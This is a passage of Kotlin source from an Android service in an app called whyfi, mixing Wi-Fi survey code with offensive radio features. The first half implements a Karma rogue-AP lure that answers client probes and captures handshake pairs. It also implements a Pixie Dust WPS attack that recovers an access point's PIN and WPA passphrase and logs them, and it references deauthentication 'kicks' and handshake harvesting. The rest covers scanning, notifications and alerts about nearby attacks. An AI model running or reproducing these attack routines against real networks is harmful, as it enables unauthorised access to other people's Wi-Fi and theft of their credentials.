                if (karmaGen.get() == gen) runCatching { UsbMonitorNative.karmaDisarm() }
            }
        }
        return@synchronized 0
    }

    fun karmaStop(reason: String = "user") = synchronized(kickLock) {
        karmaGen.incrementAndGet()
        val m = karmaMachine
        karmaJob?.cancel()
        karmaJob = null
        karmaMachine = null
        runCatching { UsbMonitorNative.karmaDisarm() }
        logMonitorEvent(KARMA_STOP_EVENT, "reason=$reason pairs=${m?.caughtPairs ?: 0} clients=${m?.clients?.size ?: 0}")
        _monitorState.update { it.copy(karma = null) }
    }

    private fun karmaOurMac(): String {
        if (karmaOurMacV.isNotEmpty()) return karmaOurMacV
        val r = java.security.SecureRandom()
        karmaOurMacV = (listOf(0x02) + List(5) { r.nextInt(256) })
            .joinToString(":") { "%02x".format(it) }
        return karmaOurMacV
    }

    /** The loop: drain, feed the machine, send its answers, log catches. */
    private suspend fun runKarma(gen: Long, our: String, machine: com.whyfi.app.usbmon.Karma) {
        // Gated frames (karmaSend 0 = wrong channel for a moment) retry
        // oldest-first; radio refusals (-1) and exceptions DROP — a frame
        // the radio rejected will never fly, and the client retransmits on
        // its own. Bounded and fresh: at most 16, nothing older than 1 s
        // (stale frames carry outdated seq/replay, security review round 9).
        class Pending(val frame: ByteArray, val atMs: Long)
        val pending = ArrayDeque<Pending>()
        fun send(frame: ByteArray): Int =
            runCatching { UsbMonitorNative.karmaSend(frame) }.getOrDefault(-1)
        while (kotlinx.coroutines.currentCoroutineContext().isActive && karmaGen.get() == gen) {
            val now = System.currentTimeMillis()
            while (!pending.isEmpty() && now - pending.first().atMs > 1000) pending.removeFirst()
            while (pending.size > 16) pending.removeLast()
            while (pending.isNotEmpty() && send(pending.first().frame) == 1) pending.removeFirst()
            for ((kind, frame) in karmaDrain()) {
                val event = when (kind) {
                    "probe" -> com.whyfi.app.usbmon.Karma.In.Probe(
                        com.whyfi.app.usbmon.KarmaFrames.transmitter(frame),
                        com.whyfi.app.usbmon.KarmaFrames.probeSsid(frame))
                    "auth" -> com.whyfi.app.usbmon.Karma.In.Auth(
                        com.whyfi.app.usbmon.KarmaFrames.transmitter(frame))
                    "assoc" -> com.whyfi.app.usbmon.Karma.In.Assoc(
                        com.whyfi.app.usbmon.KarmaFrames.transmitter(frame),
                        com.whyfi.app.usbmon.KarmaFrames.assocSsid(frame).ifBlank { null })
                    "eapol" -> if (com.whyfi.app.usbmon.KarmaFrames.isEapolM2(frame))
                        com.whyfi.app.usbmon.Karma.In.EapolM2(
                            com.whyfi.app.usbmon.KarmaFrames.transmitter(frame)) else null
                    else -> null
                } ?: continue
                val before = machine.caughtPairs
                for (out in machine.on(event)) {
                    // Emission order is preserved (addLast — a gated assocResp
                    // must stay ahead of its M1, round 9); the tick above
                    // still retries oldest-first.
                    if (send(out) == 0) pending.addLast(Pending(out, System.currentTimeMillis()))
                }
                if (machine.caughtPairs > before) {
                    val client = com.whyfi.app.usbmon.KarmaFrames.transmitter(frame)
                    val ssid = machine.ssidOf(client).orEmpty()
                    logMonitorEvent(KARMA_CLIENT_EVENT, "mac=$client ssid=${com.whyfi.app.usbmon.MonitorMission.escapeField(ssid)} pair=${machine.caughtPairs}")
                    _monitorState.update {
                        it.copy(
                            karma = it.karma?.copy(pairs = machine.caughtPairs, clients = machine.clients.size),
                            // Salt keyed by the CLIENT: any-probe mode catches
                            // several SSIDs at once and one BSSID-keyed entry
                            // cannot tell them apart (review). Task 7's salt
                            // chain looks the pair's client up here.
                            karmaSsids = it.karmaSsids + (client to ssid),
                        )
                    }
                }
            }
            kotlinx.coroutines.delay(200)
        }
    }

    private fun karmaDrain(): List<Pair<String, ByteArray>> =
        runCatching { UsbMonitorNative.karmaEvents() }.getOrDefault("")
            .lineSequence().filter { it.isNotBlank() }.mapNotNull { line ->
                val i = line.indexOf('\t')
                if (i <= 0) return@mapNotNull null
                val hexd = line.substring(i + 1)
                if (hexd.length % 2 != 0 || hexd.length / 2 < 24) return@mapNotNull null
                runCatching {
                    line.substring(0, i) to ByteArray(hexd.length / 2) { j ->
                        ((Character.digit(hexd[2 * j], 16) shl 4) or Character.digit(hexd[2 * j + 1], 16)).toByte()
                    }
                }.getOrNull()
            }.toList()

    /** The lure's target: the AP row's facts (targeted) or the any-probe
     *  defaults. [rsnIes] maps observed SSIDs to cloned RSN IEs. */
    data class KarmaTarget(val ssid: String?, val channel: Int, val rsnIes: Map<String, ByteArray> = emptyMap())

    // 🪄 Pixie dust (plan Task 6): the association + EAP-WSC exchange driver.
    // One active radio op: wpsStart replaces a kick/harvest, and native
    // refuses kickStart while armed (the review discipline).
    private var wpsJob: kotlinx.coroutines.Job? = null
    private var wpsOurMac: String = ""
    /** Session generation (review): a replaced or stopped run's coroutine
     *  must neither disarm the NEW session's native arm nor overwrite the
     *  newer sticky result. */
    private val wpsGen = java.util.concurrent.atomic.AtomicLong(0)

    fun wpsStart(ap: String, ssid: String, channel: Int): Int = synchronized(kickLock) {
        if (!_monitorState.value.running) return@synchronized -1
        harvestStop()
        // A running lure is replaced: stop it synchronously (final review —
        // native wpsArm would otherwise refuse karmaArmed() forever).
        if (_monitorState.value.karma != null) {
            karmaGen.incrementAndGet()
            karmaJob?.cancel()
            val m = karmaMachine
            karmaMachine = null
            runCatching { UsbMonitorNative.karmaDisarm() }
            logMonitorEvent(KARMA_STOP_EVENT, "reason=replaced pairs=${m?.caughtPairs ?: 0} clients=${m?.clients?.size ?: 0}")
            _monitorState.update { it.copy(karma = null) }
        }
        wpsJob?.cancel()  // its finally checks the generation; it disarms nothing
        val gen = wpsGen.incrementAndGet()
        val arm = runCatching { UsbMonitorNative.wpsArm(ap, wpsOurMac(), channel) }.getOrDefault(-1)
        if (arm != 0) return@synchronized -1
        logMonitorEvent(WPS_START_EVENT, "ap=$ap ssid=$ssid channel=$channel our=${wpsOurMac()}")
        _monitorState.update { it.copy(wps = WpsState(ap, ssid, "associating")) }
        val ourMac = wpsOurMac()
        wpsJob = serviceScope.launch(kotlinx.coroutines.Dispatchers.IO) {
            try {
                runWps(ap, ssid, ourMac, gen)
            } finally {
                if (wpsGen.get() == gen) runCatching { UsbMonitorNative.wpsDisarm() }
            }
        }
        return@synchronized 0
    }

    fun wpsStop() = synchronized(kickLock) {
        wpsGen.incrementAndGet()  // stale runs disarm/overwrite nothing
        wpsJob?.cancel()
        wpsJob = null
        runCatching { UsbMonitorNative.wpsDisarm() }
        logMonitorEvent(WPS_RESULT_EVENT, "reason=user")
        _monitorState.update { it.copy(wps = null) }
    }

    /** A locally administered MAC, stable for this process (the AP never sees
     *  it change mid-mission; a reboot gets a new one — harmless). */
    private fun wpsOurMac(): String {
        if (wpsOurMac.isNotEmpty()) return wpsOurMac
        val r = java.security.SecureRandom()
        wpsOurMac = (listOf(0x02) + List(5) { r.nextInt(256) })
            .joinToString(":") { "%02x".format(it) }
        return wpsOurMac
    }

    private fun macBytes(mac: String): ByteArray = mac.split(':').map { it.toInt(16).toByte() }.toByteArray()

    /** Drain native events: (kind, frame) pairs. */
    private fun wpsDrain(): List<Pair<String, ByteArray>> =
        runCatching { UsbMonitorNative.wpsEvents() }.getOrDefault("")
            .lineSequence().filter { it.isNotBlank() }.mapNotNull { line ->
                val i = line.indexOf('\t')
                if (i <= 0) return@mapNotNull null
                val hexd = line.substring(i + 1)
                if (hexd.length % 2 != 0) return@mapNotNull null
                runCatching {
                    line.substring(0, i) to ByteArray(hexd.length / 2) { j ->
                        ((Character.digit(hexd[2 * j], 16) shl 4) or Character.digit(hexd[2 * j + 1], 16)).toByte()
                    }
                }.getOrNull()
            }.toList()

    private fun wpsSend(frame: ByteArray): Boolean =
        runCatching { UsbMonitorNative.wpsSend(frame) }.getOrDefault(0) == 1

    /** One EAP exchange: associate, then pump the enrollee to its
     *  conclusion. Retransmits the pending frame every 2 s; 30 s budget. */
    private suspend fun wpsExchange(enrollee: com.whyfi.app.usbmon.WpsEnrollee, ap: String, our: String, ssid: String): com.whyfi.app.usbmon.WpsEnrollee.Step {
        val apB = macBytes(ap)
        val ourB = macBytes(our)
        fun send(f: ByteArray) = wpsSend(f)
        val deadline = System.nanoTime() + 30_000_000_000L
        // Associate (auth, then assoc) with retransmit.
        var authOk = false
        var assocOk = false
        var phaseLogged = ""
        fun logPhase(phase: String) {
            if (phase != phaseLogged) {
                phaseLogged = phase
                logMonitorEvent(WPS_PHASE_EVENT, phase)
            }
        }
        logPhase("auth sent")
        var pending: ByteArray? = com.whyfi.app.usbmon.WpsFrames.authReq(ourB, apB)
        var lastSend = 0L
        var step: com.whyfi.app.usbmon.WpsEnrollee.Step = com.whyfi.app.usbmon.WpsEnrollee.Step.Send(emptyList())
        while (System.nanoTime() < deadline && kotlinx.coroutines.currentCoroutineContext().isActive) {
            val now = System.nanoTime()
            pending?.let { p ->
                if (now - lastSend > 1_500_000_000L) {
                    if (send(p)) lastSend = now
                }
            }
            if (pending == null && step is com.whyfi.app.usbmon.WpsEnrollee.Step.Send) {
                // Feed any new frames; send the enrollee's output.
                var sent = false
                for (f in step.frames) if (send(com.whyfi.app.usbmon.WpsFrames.eapolToAp(f, ourB, apB))) sent = true
                if (sent) lastSend = now
                step = com.whyfi.app.usbmon.WpsEnrollee.Step.Send(emptyList())
            }
            kotlinx.coroutines.delay(120)
            for ((kind, frame) in wpsDrain()) when (kind) {
                "auth" -> if (!authOk) {
                    val st = com.whyfi.app.usbmon.WpsFrames.authStatus(frame)
                    if (st != null) {
                        if (st != 0) return com.whyfi.app.usbmon.WpsEnrollee.Step.Failed("Auth refused ($st)")
                        authOk = true
                        logPhase("auth ok")
                        pending = com.whyfi.app.usbmon.WpsFrames.assocReq(ourB, apB, ssid,
                            ByteArray(16) { it.toByte() })
                        lastSend = 0
                    }
                }
                "assoc" -> if (authOk && !assocOk) {
                    val st = com.whyfi.app.usbmon.WpsFrames.assocStatus(frame)
                    if (st != null) {
                        if (st != 0) return com.whyfi.app.usbmon.WpsEnrollee.Step.Failed("Assoc refused ($st)")
                        assocOk = true
                        logPhase("assoc ok")
                        pending = null
                        step = enrollee.start()
                    }
                }
                "eapol" -> if (assocOk) {
                    val payload = com.whyfi.app.usbmon.WpsFrames.eapolPayload(frame) ?: continue
                    logPhase("eapol rx ${payload.size}B")
                    step = enrollee.onFrame(payload)
                }
            }
            when (step) {
                is com.whyfi.app.usbmon.WpsEnrollee.Step.Send -> {
                    var sent = false
                    for (f in step.frames) if (send(com.whyfi.app.usbmon.WpsFrames.eapolToAp(f, ourB, apB))) sent = true
                    if (sent) { lastSend = now; step = com.whyfi.app.usbmon.WpsEnrollee.Step.Send(emptyList()) }
                }
                is com.whyfi.app.usbmon.WpsEnrollee.Step.ProbeDone,
                is com.whyfi.app.usbmon.WpsEnrollee.Step.PinDone,
                is com.whyfi.app.usbmon.WpsEnrollee.Step.Finished,
                is com.whyfi.app.usbmon.WpsEnrollee.Step.Failed -> return step
                else -> {}
            }
        }
        logPhase("timeout (last: $phaseLogged)")
        return com.whyfi.app.usbmon.WpsEnrollee.Step.Failed("Timeout")
    }

    private suspend fun runWps(ap: String, ssid: String, our: String, gen: Long) {
        fun setPhase(phase: String, pin: String? = null, psk: String? = null) {
            _monitorState.update { it.copy(wps = WpsState(ap, ssid, phase, pin, psk)) }
        }
        setPhase("probe")
        val probe = wpsExchange(com.whyfi.app.usbmon.WpsEnrollee(macBytes(our), macBytes(ap), ssid), ap, our, ssid)
        val material = (probe as? com.whyfi.app.usbmon.WpsEnrollee.Step.ProbeDone)?.material
            ?: return finishWps(ap, ssid, (probe as? com.whyfi.app.usbmon.WpsEnrollee.Step.Failed)?.reason ?: "probe failed", gen = gen)
        val first = com.whyfi.app.usbmon.WpsPixie.recoverHalf(material, material.rHash1, material.rSNonce1)
            ?: return finishWps(ap, ssid, "first PIN half not recoverable", gen = gen)
        setPhase("second half")
        val half = wpsExchange(com.whyfi.app.usbmon.WpsEnrollee(macBytes(our), macBytes(ap), ssid, knownFirstHalf = first), ap, our, ssid)
        val pin = (half as? com.whyfi.app.usbmon.WpsEnrollee.Step.PinDone)?.pin
            ?: return finishWps(ap, ssid, (half as? com.whyfi.app.usbmon.WpsEnrollee.Step.Failed)?.reason ?: "second half failed", gen = gen)
        setPhase("full run", pin = pin)
        val done = wpsExchange(com.whyfi.app.usbmon.WpsEnrollee(macBytes(our), macBytes(ap), ssid, knownPin = pin), ap, our, ssid)
        val psk = (done as? com.whyfi.app.usbmon.WpsEnrollee.Step.Finished)?.psk
        finishWps(ap, ssid, (done as? com.whyfi.app.usbmon.WpsEnrollee.Step.Failed)?.reason, pin, psk, gen = gen)
    }

    private fun finishWps(ap: String, ssid: String, error: String?, pin: String? = null, psk: String? = null, gen: Long? = null) {
        if (gen != null && wpsGen.get() != gen) return  // a newer run owns the state
        logMonitorEvent(WPS_RESULT_EVENT,
            "ap=$ap ssid=${com.whyfi.app.usbmon.MonitorMission.escapeField(ssid)}" +
                (pin?.let { " pin=$it" } ?: "") + (psk?.let { " psk=$it" } ?: "") +
                (error?.let { " reason=$it" } ?: ""))
        _monitorState.update {
            it.copy(wps = it.wps?.copy(phase = "done", pin = pin, psk = psk, error = error)
                ?: WpsState(ap, ssid, "done", pin, psk, error))
        }
    }

    /** The pair's mask: the target client's, or any client's for a BSS-wide
     *  harvest (a whole-BSS kick may bounce several clients into re-handshakes). */
    private fun harvestMask(target: MonitorKick.Target): Int? {
        val devices = _monitorState.value.devices
        return if (target.broadcast) {
            devices.asSequence().mapNotNull { it.first.handshakes[target.ap] }
                .reduceOrNull { a, b -> a or b }
        } else {
            devices.firstOrNull { it.first.mac == target.client }?.first?.handshakes?.get(target.ap)
        }
    }

    /** The recording passes go into while a scan runs (see RecordingStore). */
    @Volatile private var recordingId: String? = null

    private suspend fun beginRecording() {
        recordingId = runCatching { scanCoordinator.recordings.begin(RecordingEntity.KIND_SCAN) }.getOrNull()
    }

    /** Closes the recording; NonCancellable because it runs from a cancelled loop's finally. */
    private suspend fun endRecording() {
        val id = recordingId ?: return
        recordingId = null
        withContext(NonCancellable + Dispatchers.IO) {
            runCatching { scanCoordinator.recordings.end(id, _uiState.value.publicIp) }
        }
    }

    private suspend fun runOnePass(options: ScanOptions) {
        _uiState.update {
            it.copy(
                isScanning = true, currentPhase = null, activeRadios = emptySet(),
                wifiCount = null, cellularCount = null, bleCount = null, satelliteCount = null,
                scanOptions = options,
            )
        }
        // One passCount bump for the whole pass — the four recordXxx calls
        // below happen per radio phase, not per pass, so passCount must be
        // incremented here rather than inside any of them. See
        // SurveyTally.beginPass's own doc for why.
        surveyTally.beginPass()
        val passStartMs = SystemClock.elapsedRealtime()
        scanTrace("pass start: wifi=${options.includeWifi} cell=${options.includeCellular} " +
            "ble=${options.includeBle} gnss=${options.includeGnss}")
        // Logs a pass that runs far longer than any healthy one, with what
        // it is still waiting for — a hang otherwise leaves no trace at all.
        val watchdog = serviceScope.launch {
            while (isActive) {
                delay(PASS_WATCHDOG_MS)
                val state = _uiState.value
                val main = Looper.getMainLooper().thread.stackTrace.take(8).joinToString(" < ") { "${it.className.substringAfterLast('.')}.${it.methodName}:${it.lineNumber}" }
                scanTrace("pass still running after ${(SystemClock.elapsedRealtime() - passStartMs) / 1000} s: " +
                    "phase=${state.currentPhase} waiting for=${state.activeRadios.joinToString()} main thread: $main")
            }
        }
        val pass = try {
            scanCoordinator.runScan(
            options,
            recordingId = recordingId,
            onPhaseChange = { phase ->
                _uiState.update { it.copy(currentPhase = phase) }
                updateNotification(phaseNotificationLabel(phase))
            },
            // Dashboard's "unique devices heard"/band/strongest numbers used
            // to only update once the *entire* pass (all four radios)
            // finished. Recording each radio into surveyTally and refreshing
            // uiState.survey the moment its own phase completes means the
            // Dashboard reflects WiFi results while Cellular/BLE/GNSS are
            // still running, instead of waiting for all four.
            onPartialResult = { result ->
                when (result) {
                    is PartialScanResult.Wifi -> surveyTally.recordWifi(result.observations)
                    is PartialScanResult.Cellular -> surveyTally.recordCellular(result.observations)
                    is PartialScanResult.Ble -> surveyTally.recordBle(result.observations)
                    is PartialScanResult.Satellite -> surveyTally.recordSatellite(result.observations)
                }
                _uiState.update { state ->
                    val counts = when (result) {
                        is PartialScanResult.Wifi -> state.copy(wifiCount = result.observations.size)
                        is PartialScanResult.Cellular -> state.copy(cellularCount = result.observations.size)
                        is PartialScanResult.Ble -> state.copy(bleCount = result.observations.size)
                        is PartialScanResult.Satellite -> state.copy(satelliteCount = result.observations.size)
                    }
                    counts.copy(survey = surveyTally.snapshot())
                }
            },
            onRadioActive = { radio, active ->
                scanTrace("$radio ${if (active) "start" else "done"} after ${SystemClock.elapsedRealtime() - passStartMs} ms")
                _uiState.update { it.copy(activeRadios = if (active) it.activeRadios + radio else it.activeRadios - radio) }
            },
        )
        } catch (e: Throwable) {
            // Cancelled (Stop) or failed: either way the pass is over, and a
            // stuck isScanning would grey out Scan and Stop until force-stop.
            scanTrace("pass ${if (e is CancellationException) "cancelled" else "failed: ${e.javaClass.simpleName}: ${e.message}"} " +
                "after ${SystemClock.elapsedRealtime() - passStartMs} ms")
            _uiState.update { it.copy(isScanning = false, currentPhase = null, activeRadios = emptySet()) }
            throw e
        } finally {
            watchdog.cancel()
        }
        scanTrace("pass done in ${SystemClock.elapsedRealtime() - passStartMs} ms")
        // Speed for the walking/driving split, taken from a position the scan
        // already needed — never by waking the GPS just to ask.
        val lat = pass.latitude
        val lng = pass.longitude
        if (lat != null && lng != null) {
            motionDetector.onPassLocation(lat, lng, System.currentTimeMillis())
        }
        _uiState.update {
            it.copy(
                isScanning = false,
                currentPhase = null,
                activeRadios = emptySet(),
                completedScanCount = it.completedScanCount + 1,
                latestPass = pass,
                previousPass = it.latestPass,
                survey = surveyTally.snapshot(),
            )
        }
        // Persist only the last pass + count so the Dashboard survives a
        // restart. SurveyStats and previousPass are deliberately not persisted.
        LastScanStore.save(applicationContext, _uiState.value.completedScanCount, pass)
        if (lat != null && lng != null) {
            val position = TrackPoint(System.currentTimeMillis(), lat, lng, pass.locationAccuracyMeters?.toDouble(), pass.locationProvider)
            _uiState.update { it.copy(passPositions = (it.passPositions + position).takeLast(MAX_PASS_POSITIONS)) }
        }
        refreshPublicIp()
        fetchCatalogLabels(pass)
    }

    private fun scanTrace(message: String) =
        com.whyfi.app.diagnostics.DiagnosticTrace.log(applicationContext, "scan: $message")

    /** Labels this pass's devices with the bundled catalog (LocalSignatures). */
    private fun fetchCatalogLabels(pass: ScanSessionUploadRequest) {
        serviceScope.launch(Dispatchers.Default) {
            val catalog = LocalSignatures.catalog(applicationContext) ?: return@launch
            val labels = runCatching { LocalSignatures.labels(catalog, listOf(pass)) }.getOrNull() ?: return@launch
            _uiState.update { it.copy(catalogLabels = CatalogLabels.merge(it.catalogLabels, labels)) }
        }
    }

    /** Re-reads the public IP when it's older than PublicIp.REFRESH_MS. */
    private fun refreshPublicIp(force: Boolean = false) {
        val now = System.currentTimeMillis()
        if (!force && !PublicIp.due(_uiState.value.publicIpAtMs, now)) return
        _uiState.update { it.copy(publicIpAtMs = now) }
        serviceScope.launch(Dispatchers.IO) {
            PublicIp.fetch()?.let { ip -> _uiState.update { it.copy(publicIp = ip, publicIpAtMs = System.currentTimeMillis()) } }
        }
    }

    /** Session devices for the scan report (see SurveyTally.devices). */
    fun sessionDevices(): SurveyTally.SessionDevices = surveyTally.devices()

    /** Writes the scan report when scanning stops, so it's ready on the Scan tab. */
    private fun craftScanReport() {
        if (_uiState.value.latestPass == null) return
        serviceScope.launch {
            runCatching {
                PhoneReports.scan(applicationContext, _uiState.value, locationTrack.value, surveyTally.devices())
            }.onSuccess { file ->
                _uiState.update { it.copy(scanReportPath = file.absolutePath, scanReportPasses = it.completedScanCount) }
            }.onFailure { android.util.Log.w("ScanForegroundService", "scan report failed", it) }
        }
    }

    /** Drops the persistent notification once nothing needs us alive.
     *
     * Remote control counts as needing us alive: the whole point is that the
     * backend can reach this device while it's sitting idle, and a stopped
     * service can't be reached by anything. That does mean the notification
     * stays up permanently while armed — which is the honest signal, since
     * the phone really is standing by to scan on command. */
    private fun stopIfNothingKeepsUsAlive() {
        val state = _uiState.value
        val busy = state.isScanning || state.isContinuous || state.isLanScanning || _monitorState.value.running
        if (busy || settingsRepository.remoteControlEnabled) {
            if (!busy) updateNotification(idleNotificationText())
            return
        }
        stopForeground(STOP_FOREGROUND_REMOVE)
        stopSelf()
    }

    private fun formatInterval(seconds: Int): String = when {
        seconds < 60 -> "${seconds}s"
        seconds % 60 == 0 -> "${seconds / 60} min"
        else -> "${seconds / 60} min ${seconds % 60}s"
    }

    private fun idleNotificationText(): String =
        if (settingsRepository.remoteControlEnabled) {
            "Standing by for remote scan commands"
        } else {
            "whyfi is idle"
        }

    private fun phaseNotificationLabel(phase: ScanPhase): String = when (phase) {
        ScanPhase.RADIOS -> "Scanning WiFi, cellular, Bluetooth and GNSS…"
        ScanPhase.WIFI -> "Scanning WiFi…"
        ScanPhase.CELLULAR -> "Reading cellular info…"
        ScanPhase.BLE -> "Scanning Bluetooth devices…"
        ScanPhase.GNSS -> "Reading GNSS satellites…"
        ScanPhase.UPLOADING -> "Queuing for upload…"
        ScanPhase.DONE -> "Done"
    }

    private fun updateNotification(text: String) {
        val manager = getSystemService(NotificationManager::class.java) ?: return
        manager.notify(NOTIFICATION_ID, buildNotification(text))
    }

    private fun buildNotification(text: String): Notification {
        val openAppIntent = PendingIntent.getActivity(
            this, 0, Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT,
        )
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("whyfi scanner")
            .setContentText(text)
            .setSmallIcon(R.drawable.ic_notification)
            .setContentIntent(openAppIntent)
            .setOngoing(true)
            .setOnlyAlertOnce(true)
            .build()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) return
        val channel = NotificationChannel(CHANNEL_ID, "Scanning", NotificationManager.IMPORTANCE_LOW)
        getSystemService(NotificationManager::class.java)?.createNotificationChannel(channel)
        getSystemService(NotificationManager::class.java)?.createNotificationChannel(
            NotificationChannel(MONITOR_MOVE_CHANNEL_ID, "Monitor field prompts", NotificationManager.IMPORTANCE_DEFAULT))
        getSystemService(NotificationManager::class.java)?.createNotificationChannel(
            NotificationChannel(CO_TRAVEL_CHANNEL_ID, "Travelling with you (USB)", NotificationManager.IMPORTANCE_HIGH))
        getSystemService(NotificationManager::class.java)?.createNotificationChannel(
            NotificationChannel(THREAT_CHANNEL_ID, "Threats near you (USB)", NotificationManager.IMPORTANCE_HIGH))
    }

    private fun showMonitorMoveSuggestion() {
        val openApp = PendingIntent.getActivity(this, 0, Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT)
        val notification = NotificationCompat.Builder(this, MONITOR_MOVE_CHANNEL_ID)
            .setSmallIcon(R.drawable.ic_notification)
            .setContentTitle("Move for new WiFi observations")
            .setContentText("No new AP or distinct receiver position for 2 minutes. Try another spot.")
            .setContentIntent(openApp)
            .setAutoCancel(true)
            .build()
        getSystemService(NotificationManager::class.java)?.notify(MONITOR_MOVE_NOTIFICATION_ID, notification)
    }

    /** 👣 One notification per device and mission; ⊘ in Net ops → With me silences a device. */
    private fun showCoTravelAlert(mac: String, name: String, summary: String) {
        val openApp = PendingIntent.getActivity(this, 0, Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT)
        val notification = NotificationCompat.Builder(this, CO_TRAVEL_CHANNEL_ID)
            .setSmallIcon(R.drawable.ic_notification)
            .setContentTitle("👣 Travelling with you: $name")
            .setContentText("$mac heard at $summary. See USB → Net ops → With me.")
            .setStyle(NotificationCompat.BigTextStyle().bigText(
                "$mac heard at $summary. See USB → Net ops → 👣 With me and the Track map. ⊘ there stops alerts for it."))
            .setContentIntent(openApp)
            .setAutoCancel(true)
            .build()
        getSystemService(NotificationManager::class.java)?.notify(CO_TRAVEL_NOTIFICATION_BASE + (mac.hashCode() and 0xFFF), notification)
    }

    /** ⚠ One notification per threat subject and mission (docs/net-ops-threats.md
     * Phase 2): a burst of deauth/disassoc/CSA or an evil twin. ⊘ in Net ops
     * → ⚠ Threats silences the sender (or SSID) — the fold skips ignored
     * subjects, so nothing new is ever alerted for them. */
    private fun showThreatAlert(what: String, details: String) {
        val openApp = PendingIntent.getActivity(this, 0, Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT)
        val notification = NotificationCompat.Builder(this, THREAT_CHANNEL_ID)
            .setSmallIcon(R.drawable.ic_notification)
            .setContentTitle("⚠ $what")
            .setContentText("$details. See USB → Net ops → ⚠ Threats.")
            .setStyle(NotificationCompat.BigTextStyle().bigText(
                "$details. Receive-only: happening around you, not caused by this phone. " +
                    "See USB → Net ops → ⚠ Threats; ⊘ there silences a sender."))
            .setContentIntent(openApp)
            .setAutoCancel(true)
            .build()
        getSystemService(NotificationManager::class.java)?.notify(THREAT_NOTIFICATION_BASE + (what.hashCode() and 0xFFF), notification)
    }

    override fun onDestroy() {
        stopMonitor("service_destroyed")
        serviceScope.cancel()
        super.onDestroy()
    }

    companion object {
        private const val MAX_PASS_POSITIONS = 2_000
        /** A healthy pass takes 6–15 s (radios plus first-fix wait). */
        private const val PASS_WATCHDOG_MS = 60_000L
        private const val CHANNEL_ID = "whyfi_scanning"
        private const val NOTIFICATION_ID = 1001
        private const val MONITOR_MOVE_CHANNEL_ID = "whyfi_monitor_move"
        private const val MONITOR_MOVE_NOTIFICATION_ID = 1002
        private const val CO_TRAVEL_CHANNEL_ID = "whyfi_cotravel"
        private const val CO_TRAVEL_NOTIFICATION_BASE = 3000
        private const val THREAT_CHANNEL_ID = "whyfi_threats"
        private const val THREAT_NOTIFICATION_BASE = 4000
        const val CO_TRAVEL_EVENT = "co_travel_alert"

        /** Mission log line for a flagged deauth/disassoc sender. */
        const val THREAT_EVENT = "threat"

        /** Mission log line for an armed kick this phone sent. */
        const val KICK_EVENT = "kick"

        /** Mission log line for a continuous kick going live. */
        const val KICK_START_EVENT = "kick_start"
        const val KARMA_START_EVENT = "karma_start"
        const val KARMA_STOP_EVENT = "karma_stop"
        const val KARMA_CLIENT_EVENT = "karma_client"

        /** Mission log line for a continuous kick ending (user stop or the capture's end). */
        const val KICK_STOP_EVENT = "kick_stop"

        /** Mission log line for a 🔑 harvest going live (kick + handshake watch). */
        const val HARVEST_START_EVENT = "harvest_start"

        /** Mission log line for a 🔑 harvest ending (complete or timeout). */
        const val HARVEST_STOP_EVENT = "harvest_stop"

        /** Mission log line for a 🪄 WPS exchange going live. */
        const val WPS_START_EVENT = "wps_start"

        /** Mission log line for a 🪄 WPS try ending (pin/psk or reason). */
        const val WPS_RESULT_EVENT = "wps_result"

        /** Mission log line for a 🪄 WPS exchange phase (bench diagnostics:
         *  where a real AP stalls — auth/assoc/eapol progress). */
        const val WPS_PHASE_EVENT = "wps_phase"

        /** Slice length for [interruptibleDelay] — the worst-case latency
         * between a remote stop arriving and the loop noticing. */
        private const val GRACEFUL_STOP_CHECK_MS = 500L
        private const val MONITOR_NOTIFICATION_INTERVAL_MS = 10_000L

        /** Ensures the service is independently started (not just bound) so
         * it survives its UI client unbinding — call before/alongside
         * binding whenever a scan is about to be triggered. */
        fun start(context: Context) {
            ContextCompat.startForegroundService(context, Intent(context, ScanForegroundService::class.java))
        }
    }
}
